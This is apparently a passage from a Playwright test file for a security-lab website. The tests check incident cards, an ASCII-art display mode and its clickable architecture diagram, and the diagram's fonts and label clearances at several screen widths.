      // In Technical Mode the incident's raw JSON is in the card too, wrapped inside it.
      await card.locator("details.incident__raw > summary").click();
      await expect(card.locator(".incident__json")).toContainText(`"id": "${EXAMPLE}"`);
      await noHorizontalScroll(page);
      await nothingPastEdge(page, "#correlation .incident__evidence");
      await nothingPastEdge(page, "#correlation .incident__json");
      for (const s of await page.locator(".scope").all()) await expect(s).toBeVisible();
      await nothingPastEdge(page, "#attack .scope");
      await nothingPastEdge(page, "#correlation .scope");
      await nothingPastEdge(page, "#evidence .scope");
    });
  }
});

// ASCII mode, the site's hidden terminal look (src/ascii): off by default, on by a link or by typing
// "ascii", remembered across visits; the architecture diagram becomes a character drawing that fits
// the page and still answers a click on a box (the node panel itself is hidden in that look).
test("ASCII mode: a link turns it on, the diagram is drawn in characters, typing ascii turns it off and it is remembered", async ({ page }) => {
  const errors = guardConsole(page);
  await page.goto("/?mock=1");
  await expect(page.locator("html")).not.toHaveClass(/ascii/);
  await expect(page.locator("pre.ascii-dg")).toHaveCount(0);
  await page.goto("/?mock=1&ascii=1");
  await expect(page.locator("html")).toHaveClass(/ascii/);
  // ASCII mode keeps its own popups beside the boxes: the node panel is not shown.
  await expect(page.locator("#diagram .np-slot")).toBeHidden();
  const dg = page.locator("pre.ascii-dg:not([hidden])").first();
  await expect(dg).toContainText("Cloudflare");
  await expect(dg).toContainText("Falco");
  // On the character grid (src/tui/cluster.css) the name is the title, set large: no banner over it.
  await expect(page.locator(".ascii-banner")).toHaveCount(0);
  await expect.poll(() => dg.evaluate((el) => el.scrollWidth <= (el.parentElement as HTMLElement).clientWidth + 1)).toBe(true);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
  // The drawing passes a click on a box to the diagram's node, which the node panel marks open.
  await dg.evaluate((pre) => {
    const lines = (pre.textContent ?? "").split("\n");
    const r = lines.findIndex((l) => l.includes("Falco Talon"));
    const rect = pre.getBoundingClientRect();
    scrollTo({ top: scrollY + rect.top + (r / (lines.length - 1)) * rect.height - innerHeight / 2, behavior: "instant" });
  });
  const at = await dg.evaluate((pre) => {
    const lines = (pre.textContent ?? "").split("\n");
    const r = lines.findIndex((l) => l.includes("Falco Talon"));
    const c = lines[r].indexOf("Falco Talon") + 3;
    const rect = pre.getBoundingClientRect();
    return { x: rect.left + ((c + 0.5) / [...lines[0]].length) * rect.width, y: rect.top + ((r + 0.5) / (lines.length - 1)) * rect.height };
  });
  // With a pointer that hovers, the box's short words pop up beside it first.
  if (test.info().project.name === "desktop") {
    await page.mouse.move(at.x, at.y);
    await expect(page.locator(".ascii-tip:not([hidden])")).toContainText("Falco Talon");
  }
  await page.mouse.click(at.x, at.y);
  await expect(page.locator('.dg-node[data-node="talon"][aria-expanded="true"]').first()).toBeAttached();
  await page.locator("body").press("Escape");
  await page.keyboard.type("ascii");
  await expect(page.locator("html")).not.toHaveClass(/ascii/);
  await expect(page.locator("pre.ascii-dg, .ascii-bg, .ascii-banner")).toHaveCount(0);
  await page.goto("/?mock=1");
  await expect(page.locator("html")).not.toHaveClass(/ascii/);
  expect(errors).toEqual([]);
});

// The diagram set in the fonts it ships, measured at phone and desktop widths: the words in their boxes
// with room, every label clear of boxes, arrowheads, lines and other labels (diagram-check.ts, shared
// with the site's other repositories). Tagged @fonts: it runs again with other system fonts.
test("the diagram draws in its own fonts and keeps its clearances at every width @fonts", async ({ page }) => {
  for (const width of [360, 390, 1280]) {
    await page.setViewportSize({ width, height: 900 });
    await page.goto("/?mock=1");
    const problems = await diagramProblems(page);
    expect(await page.evaluate(() => document.fonts.check("650 14px LabDiagramSans") && document.fonts.check("10.5px LabDiagramMono"))).toBe(true);
    expect(await page.locator("svg.dg:visible .dg-label").first().evaluate((t) => getComputedStyle(t).fontFamily)).toMatch(/^"?LabDiagramSans/);
    expect(problems, `at ${width}`).toEqual([]);
  }
});
